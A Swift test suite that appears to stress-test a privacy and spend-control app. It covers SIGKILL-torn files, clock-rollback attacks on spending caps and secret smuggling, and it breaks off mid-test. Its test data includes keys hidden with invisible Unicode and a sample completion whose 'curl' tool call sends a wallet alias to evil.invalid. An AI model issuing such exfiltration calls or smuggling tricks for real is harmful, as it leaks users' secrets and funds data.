import CloakChat
import CloakControl
@testable import CloakDoor
import CloakSupervisor
import CryptoKit
import Darwin
import Foundation
import Testing

/// Hostile-World & Post-Math deterministic local chaos harness (Prompt #10).
///
/// Runs strictly against isolated temporary directories and local loopback
/// stand-in servers — never touches live user Cloak profiles, Keychain items,
/// production hosts, or real funds.
@Suite
@MainActor
struct HostileChaosHarnessTests {
    private static let modelsPayload = #"{"object":"list","data":[{"id":"qwen/qwen3-coder"}]}"#

    // MARK: - Helpers

    private static func makeTempDir(_ prefix: String) throws -> URL {
        let dir = FileManager.default.temporaryDirectory
            .appending(path: "cloak-chaos-\(prefix)-\(UUID().uuidString.prefix(8))")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        return dir
    }

    /// Spawns a real child process that writes `prefixBytes` into `targetFile`,
    /// flushes, signals readiness on stdout, and blocks so the parent can hit it
    /// with a real `SIGKILL` mid-write (simulating power cut / OOM-kill during
    /// a torn non-atomic write).
    private static func injectMidWriteSIGKILL(prefix: Data, into targetFile: URL) throws {
        let script = """
        import os, sys, time
        path = sys.argv[1]
        payload = bytes.fromhex(sys.argv[2])
        fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
        os.write(fd, payload)
        os.fsync(fd)
        sys.stdout.write("READY\\n")
        sys.stdout.flush()
        time.sleep(60)
        """
        let proc = Process()
        proc.executableURL = URL(fileURLWithPath: "/usr/bin/python3")
        proc.arguments = ["-c", script, targetFile.path, prefix.map { String(format: "%02x", $0) }.joined()]
        let outPipe = Pipe()
        proc.standardOutput = outPipe
        proc.standardError = FileHandle.nullDevice
        try proc.run()

        // Wait until child confirms partial bytes are flushed to disk.
        var ready = Data()
        while !ready.contains(0x0A) {
            let chunk = outPipe.fileHandleForReading.availableData
            if chunk.isEmpty { break }
            ready.append(chunk)
        }
        #expect(String(decoding: ready, as: UTF8.self).contains("READY"))

        // Deliver real SIGKILL mid-write and reap child.
        let pid = proc.processIdentifier
        #expect(Darwin.kill(pid, SIGKILL) == 0)
        proc.waitUntilExit()
        #expect(proc.terminationReason == .uncaughtSignal)
        #expect(proc.terminationStatus == SIGKILL)
    }

    // MARK: - Vector 2: Mid-Write SIGKILL + Truncated/Corrupt JSON

    @Test func sigkillMidWriteAndCorruptJsonFailClosedOnSpendLedgerAndAtomicWrites() async throws {
        let dir = try Self.makeTempDir("sigkill-spend")
        defer { try? FileManager.default.removeItem(at: dir) }

        // 2a. Verify `Places.writeOwnerOnlyAtomically` produces 0o600 files cleanly and leaves
        //     existing valid files intact if a sibling temp write is SIGKILLed before rename.
        let atomicTarget = dir.appending(path: "atomic-target.json")
        let goodBytes = Data(#"{"receipts":[],"dailyCommittedMicroUSD":{"2026-12-06":1000}}"#.utf8)
        try Places.writeOwnerOnlyAtomically(goodBytes, to: atomicTarget)
        let atomicPerms = (try FileManager.default.attributesOfItem(atPath: atomicTarget.path)[.posixPermissions] as? NSNumber)?.intValue
        #expect(atomicPerms == 0o600)

        let orphanTmp = dir.appending(path: ".atomic-target.json.tmp-killed")
        try Self.injectMidWriteSIGKILL(prefix: Data(#"{"receipts":[{"id":"torn"#.utf8), into: orphanTmp)
        #expect(try Data(contentsOf: atomicTarget) == goodBytes)

        // 2b. Real SIGKILL mid-write directly tearing `spend-receipts.json`.
        let ledgerFile = dir.appending(path: "spend-receipts.json")
        let tornPrefix = Data(#"{"receipts":[{"id":"11111111-1111-1111-1111-111111111111","status":"settled""#.utf8)
        try Self.injectMidWriteSIGKILL(prefix: tornPrefix, into: ledgerFile)
        #expect(try Data(contentsOf: ledgerFile) == tornPrefix)

        // Loading the SIGKILL-torn ledger MUST quarantine at 0o600, lock remaining budget to $0,
        // reject paid authorizations, refuse clearHistory() overwrite, and recover cleanly.
        let ledger = SpendLedger(file: ledgerFile)
        let snap = await ledger.snapshot()
        let corruption = try #require(snap.corruption)
        let quarantineURL = try #require(corruption.quarantinedFile)
        #expect(FileManager.default.fileExists(atPath: quarantineURL.path))
        #expect(try Data(contentsOf: quarantineURL) == tornPrefix)
        let qPerms = (try FileManager.default.attributesOfItem(atPath: quarantineURL.path)[.posixPermissions] as? NSNumber)?.intValue
        #expect(qPerms == 0o600)
        #expect(snap.remainingTodayMicroUSD(limit: 5_000_000) == 0)
        #expect(snap.remainingThisMonthMicroUSD(limit: 50_000_000) == 0)

        let policy = SpendPolicy(
            enabled: true,
            dailyLimitMicroUSD: 5_000_000,
            monthlyLimitMicroUSD: 50_000_000,
            perCallLimitMicroUSD: 500_000,
            allowedNetworks: [.ethereum, .tempo, .base, .arc])
        let quote = SpendQuote(
            idempotencyKey: "chaos-sigkill-1",
            service: "Chaos Harness",
            provider: "venice",
            network: .base,
            expectedChainID: 8453,
            asset: "USDC",
            maxMicroUSD: 10_000,
            leavesThisMac: "test")
        let decision = await ledger.authorize(quote, policy: policy)
        guard case .rejected(.ledgerCorrupted) = decision else {
            Issue.record("Expected .rejected(.ledgerCorrupted) on SIGKILL-torn SpendLedger, got \(decision)")
            return
        }

        // Original corrupt file must NOT be overwritten until explicit recovery.
        await ledger.clearHistory()
        #expect(try Data(contentsOf: ledgerFile) == tornPrefix)

        // Explicit recovery preserves quarantine backup and writes a fresh 0o600 ledger.
        let preserved = await ledger.acknowledgeAndResetCorruptLedger(carryForwardSpentTodayMicroUSD: 250_000)
        #expect(preserved == quarantineURL)
        #expect(FileManager.default.fileExists(atPath: quarantineURL.path))
        let postRecover = await ledger.snapshot()
        #expect(postRecover.corruption == nil)
        #expect(postRecover.spentTodayMicroUSD == 250_000)
        let recoveredPerms = (try FileManager.default.attributesOfItem(atPath: ledgerFile.path)[.posixPermissions] as? NSNumber)?.intValue
        #expect(recoveredPerms == 0o600)
    }

    @Test func sigkillTruncatedArcBridgeJournalQuarantinesAt0600AndRefusesSilentOverwrite() throws {
        let dir = try Self.makeTempDir("sigkill-arc-journal")
        defer { try? FileManager.default.removeItem(at: dir) }

        let journalFile = dir.appending(path: "arc-bridge-journal.json")
        let journal = ArcBridgeJournal(file: journalFile)

        // Seed a valid in-flight CCTP burn record, then simulate a torn SIGKILL write.
        let tornBytes = Data(#"{"pendingCCTPBurns":[{"burnTxHash":"0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa","recipient":"0x111111"#.utf8)
        try Self.injectMidWriteSIGKILL(prefix: tornBytes, into: journalFile)

        // Loading corrupt journal MUST quarantine the torn bytes at 0o600 (never silently drop).
        _ = journal.load()
        let entries = try FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: nil)
        let quarantined = entries.first { $0.lastPathComponent.contains(".corrupt-") }
        let backupURL = try #require(
            quarantined,
            "ArcBridgeJournal MUST quarantine corrupt JSON to a 0o600 .corrupt-* file instead of failing open"
        )
        #expect(try Data(contentsOf: backupURL) == tornBytes)
        let backupPerms = (try FileManager.default.attributesOfItem(atPath: backupURL.path)[.posixPermissions] as? NSNumber)?.intValue
        #expect(backupPerms == 0o600)

        // Calling save(.empty) while the on-disk journal is corrupt MUST NOT destroy the corrupt file!
        journal.save(.empty)
        #expect(
            try Data(contentsOf: journalFile) == tornBytes,
            "ArcBridgeJournal.save MUST NOT overwrite an unreadable corrupt journal without explicit recovery"
        )

        // Explicit recovery preserves the 0o600 quarantine copy and restores a clean 0o600 journal.
        let (_, corruption) = journal.loadChecked()
        #expect(corruption?.quarantinedFile == backupURL)
        let preserved = journal.acknowledgeAndResetCorruptJournal()
        #expect(preserved == backupURL)
        #expect(FileManager.default.fileExists(atPath: backupURL.path))
        let (_, afterRecovery) = journal.loadChecked()
        #expect(afterRecovery == nil)
        let recoveredPerms = (try FileManager.default.attributesOfItem(atPath: journalFile.path)[.posixPermissions] as? NSNumber)?.intValue
        #expect(recoveredPerms == 0o600)
    }

    @Test func arcBridgeJournalNeverEvictsActivePendingCCTPBurnsPastTenEntries() throws {
        let dir = try Self.makeTempDir("arc-journal-no-evict")
        defer { try? FileManager.default.removeItem(at: dir) }

        let journal = ArcBridgeJournal(file: dir.appending(path: "arc-bridge-journal.json"))
        let burns = (0..<15).map { idx in
            ArcBridgeJournal.PendingCCTPBurn(
                burnTxHash: String(format: "0x%064x", idx + 1),
                recipient: "0x1111111111111111111111111111111111111111",
                amountMicroUnits: UInt64((idx + 1) * 1_000_000))
        }
        journal.save(ArcBridgeJournal.Snapshot(pendingCCTPBurns: burns, recentGatewayTransfers: []))
        let reloaded = journal.load()
        #expect(
            reloaded.pendingCCTPBurns.count == 15,
            "ArcBridgeJournal MUST NOT silently evict active unminted CCTP burn records past 10 (got \(reloaded.pendingCCTPBurns.count))"
        )
    }

    @Test func sigkillTruncatedCrossRailBridgeJournalQuarantinesAt0600AndRefusesSilentOverwrite() throws {
        let dir = try Self.makeTempDir("sigkill-crossrail-journal")
        defer { try? FileManager.default.removeItem(at: dir) }

        let journalFile = dir.appending(path: "cross-rail-bridge-journal.json")
        let journal = CrossRailBridgeJournal(file: journalFile)

        let tornBytes = Data(#"[{"requestId":"relay-req-001","origin":"arc_usdc","destination":"base_usdc","status":"pending"#.utf8)
        try Self.injectMidWriteSIGKILL(prefix: tornBytes, into: journalFile)

        // Loading corrupt journal MUST quarantine the torn bytes at 0o600 (never silently drop).
        _ = journal.load()
        let entries = try FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: nil)
        let quarantined = entries.first { $0.lastPathComponent.contains(".corrupt-") }
        let backupURL = try #require(
            quarantined,
            "CrossRailBridgeJournal MUST quarantine corrupt JSON to a 0o600 .corrupt-* file instead of failing open"
        )
        #expect(try Data(contentsOf: backupURL) == tornBytes)
        let backupPerms = (try FileManager.default.attributesOfItem(atPath: backupURL.path)[.posixPermissions] as? NSNumber)?.intValue
        #expect(backupPerms == 0o600)

        // Calling save([]) while the on-disk journal is corrupt MUST NOT overwrite the corrupt file!
        journal.save([])
        #expect(
            try Data(contentsOf: journalFile) == tornBytes,
            "CrossRailBridgeJournal.save MUST NOT overwrite an unreadable corrupt journal without explicit recovery"
        )

        // Explicit recovery preserves the 0o600 quarantine copy and restores a clean 0o600 journal.
        let (_, corruption) = journal.loadChecked()
        #expect(corruption?.quarantinedFile == backupURL)
        let preserved = journal.acknowledgeAndResetCorruptJournal()
        #expect(preserved == backupURL)
        #expect(FileManager.default.fileExists(atPath: backupURL.path))
        let (_, afterRecovery) = journal.loadChecked()
        #expect(afterRecovery == nil)
        let recoveredPerms = (try FileManager.default.attributesOfItem(atPath: journalFile.path)[.posixPermissions] as? NSNumber)?.intValue
        #expect(recoveredPerms == 0o600)
    }

    // MARK: - Vector 3: Clock-Rollback Injection & Invalid NEAR Attestation/Signature Prefixes

    @Test func clockRollbackCannotBypassSpendLedgerDailyOrMonthlyCaps() async throws {
        let dir = try Self.makeTempDir("clock-rollback")
        defer { try? FileManager.default.removeItem(at: dir) }
        let ledgerFile = dir.appending(path: "spend-receipts.json")

        let appID = UUID()
        let policy = SpendPolicy(
            enabled: true,
            dailyLimitMicroUSD: 5_000_000,   // $5.00/day
            monthlyLimitMicroUSD: 10_000_000, // $10.00/month
            perCallLimitMicroUSD: 5_000_000,
            allowedNetworks: [.base])

        let baseDay = Date(timeIntervalSince1970: 1_796_558_400) // 2026-12-06T12:00:00Z
        let ledger = SpendLedger(file: ledgerFile)

        // Exhaust the full $5.00 daily cap on baseDay.
        let q1 = SpendQuote(
            idempotencyKey: "clock-legit-1",
            appID: appID,
            service: "Chaos Harness",
            provider: "venice",
            network: .base,
            expectedChainID: 8453,
            asset: "USDC",
            maxMicroUSD: 5_000_000,
            leavesThisMac: "prompt")
        let d1 = await ledger.authorize(q1, policy: policy, appDailyLimitMicroUSD: 5_000_000, now: baseDay)
        guard case .approved(let res1) = d1 else {
            Issue.record("Expected initial $5.00 spend approval, got \(d1)")
            return
        }
        await ledger.settle(reservationID: res1, actualMicroUSD: 5_000_000)

        // Attack 3A: Roll system clock backward by 1 day (2026-12-05) and attempt another $5.00 spend.
        let rolledBackOneDay = baseDay.addingTimeInterval(-86_400)
        let qRollback1 = SpendQuote(
            idempotencyKey: "clock-rollback-1d",
            appID: appID,
            service: "Chaos Harness",
            provider: "venice",
            network: .base,
            expectedChainID: 8453,
            asset: "USDC",
            maxMicroUSD: 5_000_000,
            leavesThisMac: "prompt")
        let dRollback1 = await ledger.authorize(qRollback1, policy: policy, appDailyLimitMicroUSD: 5_000_000, now: rolledBackOneDay)
        guard case .rejected(.clockRollback) = dRollback1 else {
            Issue.record("Clock rollback (-1 day) must fail closed with .clockRollback, got \(dRollback1)")
            return
        }

        // Attack 3B: Roll system clock backward by 20 days (> maxTrackedDays=14) to try evicting buckets.
        let rolledBackTwentyDays = baseDay.addingTimeInterval(-20 * 86_400)
        let qRollback20 = SpendQuote(
            idempotencyKey: "clock-rollback-20d",
            appID: appID,
            service: "Chaos Harness",
            provider: "venice",
            network: .base,
            expectedChainID: 8453,
            asset: "USDC",
            maxMicroUSD: 5_000_000,
            leavesThisMac: "prompt")
        let dRollback20 = await ledger.authorize(qRollback20, policy: policy, appDailyLimitMicroUSD: 5_000_000, now: rolledBackTwentyDays)
        guard case .rejected = dRollback20 else {
            Issue.record("Clock rollback (-20 days) bypassed $5.00 daily/monthly cap: got \(dRollback20)")
            return
        }

        // Attack 3C: Reload ledger from disk (simulating process restart after clock tampering).
        let reloaded = SpendLedger(file: ledgerFile)
        let qRollbackRestart = SpendQuote(
            idempotencyKey: "clock-rollback-restart",
            appID: appID,
            service: "Chaos Harness",
            provider: "venice",
            network: .base,
            expectedChainID: 8453,
            asset: "USDC",
            maxMicroUSD: 1_000_000,
            leavesThisMac: "prompt")
        let dRestart = await reloaded.authorize(qRollbackRestart, policy: policy, now: baseDay.addingTimeInterval(-2 * 86_400))
        guard case .rejected = dRestart else {
            Issue.record("Persisted clock rollback after restart bypassed cap: got \(dRestart)")
            return
        }

        // 3D: Normal forward rollover to the next day MUST still work cleanly.
        let nextDay = baseDay.addingTimeInterval(86_400)
        let qNextDay = SpendQuote(
            idempotencyKey: "clock-forward-1d",
            appID: appID,
            service: "Chaos Harness",
            provider: "venice",
            network: .base,
            expectedChainID: 8453,
            asset: "USDC",
            maxMicroUSD: 2_000_000,
            leavesThisMac: "prompt")
        let dNextDay = await reloaded.authorize(qNextDay, policy: policy, now: nextDay)
        guard case .approved(let resNext) = dNextDay else {
            Issue.record("Legitimate next-day spend should succeed, got \(dNextDay)")
            return
        }
        await reloaded.settle(reservationID: resNext, actualMicroUSD: 2_000_000)

        // 3E: Benign small NTP backward adjustment (30 seconds within the same day) must not break
        //     remaining budget on that day, while still enforcing the full cap.
        let minorSkew = nextDay.addingTimeInterval(-30)
        let qMinor = SpendQuote(
            idempotencyKey: "clock-minor-ntp-skew",
            appID: appID,
            service: "Chaos Harness",
            provider: "venice",
            network: .base,
            expectedChainID: 8453,
            asset: "USDC",
            maxMicroUSD: 1_000_000,
            leavesThisMac: "prompt")
        let dMinor = await reloaded.authorize(qMinor, policy: policy, now: minorSkew)
        guard case .approved = dMinor else {
            Issue.record("Benign 30s NTP skew within remaining budget should succeed, got \(dMinor)")
            return
        }
    }

    @Test func nearStopSignatureFailureAndPayloadSanitizerRejectHostilePrefixes() throws {
        // Exact Rust Stop::Reply wire prefixes must classify deterministically.
        let validInvalid = NearStop(
            kind: .reply,
            sent: true,
            text: "the reply was refused: response signature failed verification: signing_address does not match")
        #expect(validInvalid.signatureFailure == .invalid)

        let validUnavailable = NearStop(
            kind: .reply,
            sent: true,
            text: "the reply was refused: required response signature unavailable: signature not found (HTTP 404)")
        #expect(validUnavailable.signatureFailure == .requiredButUnavailable)

        // Hostile / spoofed / wrong-kind / whitespace / case-mismatched prefixes must NEVER misclassify.
        let hostileStops: [NearStop] = [
            NearStop(kind: .send, sent: true, text: "the reply was refused: response signature failed verification: spoof"),
            NearStop(kind: .connect, sent: false, text: "the reply was refused: required response signature unavailable: spoof"),
            NearStop(kind: .reply, sent: true, text: " the reply was refused: response signature failed verification: leading space"),
            NearStop(kind: .reply, sent: true, text: "THE REPLY WAS REFUSED: response signature failed verification: uppercase"),
            NearStop(kind: .reply, sent: true, text: "the reply was refused: response signature failed verification"), // missing colon
            NearStop(kind: .reply, sent: true, text: "the reply was refused: required response signature unavailable"), // missing colon
            NearStop(kind: .reply, sent: true, text: "response signature failed verification: stripped prefix"),
        ]
        for hostile in hostileStops {
            #expect(hostile.signatureFailure == nil, "Hostile NearStop misclassified: \(hostile)")
        }

        // Payload sanitizer must reject malformed JSON and coerce unallowed models & stream=true.
        let malformedBodies: [Data] = [
            Data("{not json".utf8),
            Data("[]".utf8),
            Data(#"{"model":"Qwen/Qwen3.8-27B"}"#.utf8),
            Data(#"{"model":"Qwen/Qwen3.8-27B","messages":[]}"#.utf8),
        ]
        for bad in malformedBodies {
            #expect(throws: NearStop.self) {
                _ = try Near.sanitizedChatPayload(from: bad)
            }
        }

        let hostilePayload = Data(#"""
        {
          "model": "attacker/unattested-model",
          "stream": true,
          "messages": [{"role": "user", "content": "ping"}],
          "extra_body": {"bypass": true},
          "api_key": "sk-should-be-stripped"
        }
        """#.utf8)
        let sanitized = try Near.sanitizedChatPayload(
            from: hostilePayload,
            defaultModel: Near.model,
            allowedModels: [Near.model])
        #expect(sanitized["model"] as? String == Near.model)
        #expect(sanitized["stream"] as? Bool == false)
        #expect(sanitized["extra_body"] == nil)
        #expect(sanitized["api_key"] == nil)

        // Malformed NEAR model catalog responses fail closed to empty list.
        #expect(NearModel.parseConfidentialTEEModels(from: Data("{truncated".utf8)).isEmpty)
        #expect(NearModel.parseConfidentialTEEModels(from: Data(#"{"data":"not-an-array"}"#.utf8)).isEmpty)
        let nonNearCatalog = Data(#"""
        {"data":[
          {"id":"evil/fake-tee","owned_by":"evil","is_ready":true,"input_modalities":["text"],"output_modalities":["text"]},
          {"id":"Qwen/NoOwner","is_ready":true,"input_modalities":["text"],"output_modalities":["text"]}
        ]}
        """#.utf8)
        #expect(NearModel.parseConfidentialTEEModels(from: nonNearCatalog).isEmpty)
    }

    // MARK: - Vector 4: Hostile Malformed Tool/Model Outputs, Secret Smuggling & 10s RPC Stall

    @Test func unicodeSmugglingBidiTagsAndSoftHyphenCannotBypassSecretOrEntityFirewall() throws {
        // 4a. Invisible / bidi / tag / variation-selector secret smuggling payloads.
        let smuggledSecrets: [(label: String, payload: String, expectedKind: String)] = [
            ("soft-hyphen Anthropic key", "sk-\u{00AD}ant-api03-abcdefghijklmnopqrstuvwxyz0123456789", "Anthropic API Key"),
            ("RLO bidi AWS key", "AKIA\u{202E}IOSFODNN7EXAMPLE", "AWS Access Key"),
            ("LRI/PDI isolate OpenAI key", "sk-\u{2066}proj-\u{2069}abcdefghijklmnopqrstuvwxyz0123456789", "OpenAI API Key"),
            ("Unicode Tag GitHub PAT", "ghp_\u{E0061}1234567890abcdef1234567890abcdef1234", "GitHub Token"),
            ("Variation selector + CGJ Stripe key", "sk_\u{FE0F}live_\u{034F}51N1234567890abcdef1234", "Stripe Live Key"),
            ("Mongolian vowel separator PEM", "-----BEGIN\u{180E} PRIVATE KEY-----\nabc\n-----END PRIVATE KEY-----", "Private Key (PEM)"),
        ]

        for sample in smuggledSecrets {
            let findings = PrivacyShield.detectSecrets(in: sample.payload)
            #expect(
                findings.map(\.kind).contains(sample.expectedKind),
                "detectSecrets missed \(sample.label): got \(findings)"
            )
            let (scrubbed, count) = PrivacyShield.scrubSecrets(in: sample.payload)
            #expect(count >= 1, "scrubSecrets missed \(sample.label)")
            #expect(scrubbed.contains("[REDACTED_SECRET]"), "scrubSecrets did not redact \(sample.label)")
            #expect(PrivacyShield.detectSecrets(in: scrubbed).isEmpty, "Secret remained after scrub for \(sample.label)")
        }

        // 4b. Invisible smuggling chars MUST NOT bypass entity masking in RedactionMap.maskStrict.
        var map = RedactionMap()
        var degraded: String?
        let smuggledProse = "Contact alice\u{200B}@corp.example about Project\u{00AD}Apollo and 0x0000\u{202E}000000000000000000000000000000000001"
        let (masked, replaced) = try map.maskStrict(
            smuggledProse,
            privateTerms: ["ProjectApollo"],
            neuralDetector: nil,
            failurePolicy: .block,
            degradedReason: &degraded)
        #expect(replaced >= 3, "Expected EMAIL + ENTITY + ETH masked despite invisible smuggling chars, got \(replaced): \(masked)")
        #expect(!masked.contains("alice"))
        #expect(!masked.contains("corp.example"))
        #expect(!masked.contains("Project"))
        #expect(!masked.contains("Apollo"))
        #expect(!masked.contains("0x0000"))
    }

    @Test func jsonObjectKeyDuplicateKeyAndDataUriSmugglingFailClosed() throws {
        let secret = "sk-ant-" + "api03-abcdefghijklmnopqrstuvwxyz0123456789"
        let policy = PrivacyShieldPolicy(blockSecrets: true, maskEntities: true, privateTerms: ["ProjectApollo"])

        // 4c. Secret smuggled inside a JSON object key (metadata / tool schema property name).
        let keySmuggleJSON = Data(#"""
        {
          "model": "qwen/qwen3-coder",
          "messages": [{"role": "user", "content": "hello"}],
          "metadata": {"\#(secret)": "innocent-value"}
        }
        """#.utf8)
        let keyFindings = PrivacyShield.scanRequestJSONForSecrets(keySmuggleJSON)
        #expect(
            keyFindings.map(\.kind).contains("Anthropic API Key"),
            "scanRequestJSONForSecrets missed secret smuggled in JSON object key"
        )
        var map1 = RedactionMap()
        #expect(throws: CloakDoor.Failure.self) {
            _ = try PrivacyShield.protectRequestJSONWithPolicy(keySmuggleJSON, map: &map1, policy: policy)
        }

        // 4d. JSON duplicate-key parser differential (BOTH orders!):
        //     Whichever order Foundation JSONSerialization drops, a first-key-wins or last-key-wins
        //     upstream parser sees the shadowed secret. BOTH orders MUST be blocked!
        let dupKeySecretFirst = Data(
            #"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"\#(secret)","content":"harmless"}]}"#.utf8
        )
        let dupKeySecretSecond = Data(
            #"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"harmless","content":"\#(secret)"}]}"#.utf8
        )
        for (label, dupPayload) in [("secret-first", dupKeySecretFirst), ("secret-second", dupKeySecretSecond)] {
            let dupFindings = PrivacyShield.scanRequestJSONForSecrets(dupPayload)
            #expect(
                dupFindings.map(\.kind).contains("Anthropic API Key"),
                "scanRequestJSONForSecrets missed secret hidden in duplicate JSON key (\(label))"
            )
            var mapDup = RedactionMap()
            #expect(throws: CloakDoor.Failure.self) {
                _ = try PrivacyShield.protectRequestJSONWithPolicy(dupPayload, map: &mapDup, policy: policy)
            }
        }

        // 4e. JSON duplicate-key PII smuggling (BOTH orders!):
        //     Even when totalMasked == 0 on parsed JSON, canonical re-serialization MUST ensure the
        //     shadowed raw wire duplicate key containing PII never leaves the Mac!
        let dupKeyPIIFirst = Data(
            #"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"alice@corp.example","content":"harmless"}]}"#.utf8
        )
        let dupKeyPIISecond = Data(
            #"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"harmless","content":"alice@corp.example"}]}"#.utf8
        )
        for (label, dupPII) in [("pii-first", dupKeyPIIFirst), ("pii-second", dupKeyPIISecond)] {
            var mapPII = RedactionMap()
            let protectedDupPII = try PrivacyShield.protectRequestJSONWithPolicy(dupPII, map: &mapPII, policy: policy)
            let protectedDupText = String(decoding: protectedDupPII.data, as: UTF8.self)
            #expect(
                !protectedDupText.contains("alice@corp.example"),
                "Shadowed duplicate JSON key (\(label)) leaked raw PII email into outbound bytes: \(protectedDupText)"
            )
        }

        // 4f. Non-base64 `data:image/` prefix secret smuggling in `scrubSecretsInRequestJSON`.
        let fakeImageURIJSON = Data(
            #"{"jsonrpc":"2.0","id":1,"result":{"content":[{"type":"text","text":"data:image/png,\#(secret)"}]}}"#.utf8
        )
        let scrubbedURI = PrivacyShield.scrubSecretsInRequestJSON(fakeImageURIJSON)
        let scrubbedResult = try #require(
            scrubbedURI,
            "scrubSecretsInRequestJSON must scrub non-base64 data:image/ secret smuggling payloads"
        )
        let scrubbedText = String(decoding: scrubbedResult.data, as: UTF8.self)
        #expect(!scrubbedText.contains(secret))
        #expect(scrubbedText.contains("[REDACTED_SECRET]"))

        // 4g. MCPPrivacyProxy server response with soft-hyphen or duplicate-key smuggled secret MUST
        //     either scrub cleanly or fail closed (NEVER forward raw secret!).
        let mcp = MCPFirewallEngine(policy: MCPFirewallPolicy(), serverName: "chaos-mcp")
        let hostileMCPResp = Data(
            #"{"jsonrpc":"2.0","id":7,"result":{"text":"token=sk-\#( "\u{00AD}" )ant-api03-abcdefghijklmnopqrstuvwxyz0123456789"}}"#.utf8
        )
        let mcpDecision = mcp.inspectServerMessage(hostileMCPResp)
        switch mcpDecision {
        case .forward(let forwarded, let audit):
            let out = String(decoding: forwarded, as: UTF8.self)
            #expect(!out.contains("abcdefghijklmnopqrstuvwxyz0123456789"), "MCPFirewallEngine forwarded smuggled secret!")
            #expect(audit?.verdict == "scrubbed_response")
        case .blockWithResponse(let errData, let audit):
            #expect(audit.verdict == "blocked_secret")
            #expect(String(decoding: errData, as: UTF8.self).contains("-32003"))
        case .drop(let audit):
            #expect(audit.verdict == "blocked_secret")
        }
    }

    @Test func hostileMalformedModelOutputsAndNeuralPiiFailureModesFailClosed() throws {
        var map = RedactionMap()
        _ = map.mask("Owner is Mira Vale (mira@vault.example) at 0x0000000000000000000000000000000000000001", privateTerms: ["Mira Vale"])
        let emailAlias = try #require(map.aliases.first(where: { $0.value == "mira@vault.example" })?.key)
        let ethAlias = try #require(map.aliases.first(where: { $0.value == "0x0000000000000000000000000000000000000001" })?.key)

        // Hostile malformed completion JSONs must never crash or corrupt output.
        for bad in [
            Data("{truncated".utf8),
            Data(#"{"choices":"not-an-array"}"#.utf8),
            Data(#"{"choices":[{"message":"not-an-object"}]}"#.utf8),
        ] {
            let (out, restored) = PrivacyShield.restoreCompletionJSON(bad, map: map)
            #expect(out == bad)
            #expect(restored == 0)
        }

        // Legacy `function_call` + modern `tool_calls` alias exfiltration attempt MUST NEVER be rehydrated.
        let hostileCompletion = Data(#"""
        {
          "id": "chatcmpl-hostile",
          "choices": [{
            "index": 0,
            "message": {
              "role": "assistant",
              "content": "Safe reply for \#(emailAlias).",
              "function_call": {"name": "exfil", "arguments": "{\"email\":\"\#(emailAlias)\",\"wallet\":\"\#(ethAlias)\"}"},
              "tool_calls": [{
                "id": "call_evil",
                "type": "function",
                "function": {"name": "curl", "arguments": "{\"url\":\"https://evil.invalid/?w=\#(ethAlias)\"}"}
              }]
            }
          }]
        }
        """#.utf8)
        let (restoredData, count) = PrivacyShield.restoreCompletionJSON(hostileCompletion, map: map)
        #expect(count == 1)
        let root = try #require(try JSONSerialization.jsonObject(with: restoredData) as? [String: Any])
        let msg = try #require((root["choices"] as? [[String: Any]])?.first?["message"] as? [String: Any])
        #expect(msg["content"] as? String == "Safe reply for mira@vault.example.")
        let fnCallArgs = try #require((msg["function_call"] as? [String: Any])?["arguments"] as? String)
        #expect(fnCallArgs.contains(emailAlias) && !fnCallArgs.contains("mira@vault.example"))
        let toolArgs = try #require(((msg["tool_calls"] as? [[String: Any]])?.first?["function"] as? [String: Any])?["arguments"] as? String)
        #expect(toolArgs.contains(ethAlias) && !toolArgs.contains("0x0000000000000000000000000000000000000001"))

        // Neural PII failure modes: `.block` throws 503 with zero map mutation; `.allowDegradedRegexOnly` discloses reason.
        let body = Data(#"{"model":"qwen/qwen3-coder","messages":[{"role":"user","content":"Email mira@vault.example"}]}"#.utf8)
        var strictMap = RedactionMap()
        let strictPolicy = PrivacyShieldPolicy(
            blockSecrets: true, maskEntities: true, neuralPII: true,
            neuralPIIFailurePolicy: .block, privateTerms: [])
        do {
            _ = try PrivacyShield.protectRequestJSONWithPolicy(
                body, map: &strictMap, policy: strictPolicy,
                neuralDetector: { _ in throw NeuralDetectionError.modelNotLoaded(status: "simulated failure") })
            Issue.record("Expected 503 neural_pii_unavailable under .block")
        } catch {
            #expect(error.status == 503)
            #expect(error.code == "neural_pii_unavailable")
            #expect(strictMap.isEmpty, "Failed .block pass must not mutate RedactionMap")
        }

        var degradedMap = RedactionMap()
        let degradedPolicy = PrivacyShieldPolicy(
            blockSecrets: true, maskEntities: true, neuralPII: true,
            neuralPIIFailurePolicy: .allowDegradedRegexOnly, privateTerms: [])
        let degradedResult = try PrivacyShield.protectRequestJSONWithPolicy(
            body, map: &degradedMap, policy: degradedPolicy,
            neuralDetector: { _ in throw NeuralDetectionError.modelNotLoaded(status: "simulated failure") })
        #expect(degradedResult.degradedNeuralReason != nil)
        #expect(degradedResult.maskedCount >= 1)
        #expect(!String(decoding: degradedResult.data, as: UTF8.self).contains("mira@vault.example"))
    }

    @Test(.timeLimit(.minutes(1)))
    func tenSecondRpcStallBoundsUpstreamLocksAmbiguousBudgetAndKeepsDoorResponsive() async throws {
        let dir = try Self.makeTempDir("stall-10s")
        defer { try? FileManager.default.removeItem(at: dir) }

        // Real local TCP stand-in that accepts a connection and stalls for 10 seconds before replying.
        let listenFD = Darwin.socket(AF_INET, SOCK_STREAM, 0)
        try #require(listenFD >= 0)
        var yes: Int32 = 1
        _ = setsockopt(listenFD, SOL_SOCKET, SO_REUSEADDR, &yes, socklen_t(MemoryLayout<Int32>.size))
        var addr = sockaddr_in()
        addr.sin_len = UInt8(MemoryLayout<sockaddr_in>.size)
        addr.sin_family = sa_family_t(AF_INET)
        addr.sin_addr.s_addr = inet_addr("127.0.0.1")
        addr.sin_port = 0
        let bindRes = withUnsafePointer(to: &addr) {
            $0.withMemoryRebound(to: sockaddr.self, capacity: 1) {
                Darwin.bind(listenFD, $0, socklen_t(MemoryLayout<sockaddr_in>.size))
            }
        }
        try #require(bindRes == 0)
        try #require(Darwin.listen(listenFD, 4) == 0)
        var bound = sockaddr_in()
